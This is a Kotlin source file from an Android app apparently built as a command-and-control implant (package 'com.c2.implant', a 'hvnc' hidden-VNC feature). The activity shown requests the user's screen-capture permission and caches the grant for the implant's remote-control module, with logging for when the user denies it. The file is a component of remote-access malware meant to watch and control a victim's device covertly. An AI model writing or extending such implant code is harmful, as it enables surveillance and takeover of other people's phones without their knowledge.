package com.c2.implant.ui

import android.content.Intent
import android.media.projection.MediaProjectionManager
import android.os.Bundle
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.activity.result.ActivityResultLauncher
import androidx.activity.result.contract.ActivityResultContracts
import com.c2.implant.features.hvnc.ProjectionCache

class ScreenCaptureProxyActivity : ComponentActivity() {
    private lateinit var captureLauncher: ActivityResultLauncher<Intent>

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        captureLauncher = registerForActivityResult(
            ActivityResultContracts.StartActivityForResult()
        ) { result ->
            try {
                if (result.resultCode == RESULT_OK && result.data != null) {
                    // Option (a): store in static cache only. Do NOT touch HVncManager.
                    ProjectionCache.set(result.resultCode, result.data!!)
                } else {
                    ProjectionCache.clear()
                    Log.i("ScreenCaptureProxy", "user denied projection grant")
                }
            } catch (e: Throwable) {
                Log.e("ScreenCaptureProxy", "handoff failed", e)
            }
            finish()
        }
        try {
            val mpm = getSystemService(MEDIA_PROJECTION_SERVICE)
                as MediaProjectionManager
            captureLauncher.launch(mpm.createScreenCaptureIntent())
        } catch (e: Throwable) {
            Log.e("ScreenCaptureProxy", "request failed", e)
            finish()
        }
    }
}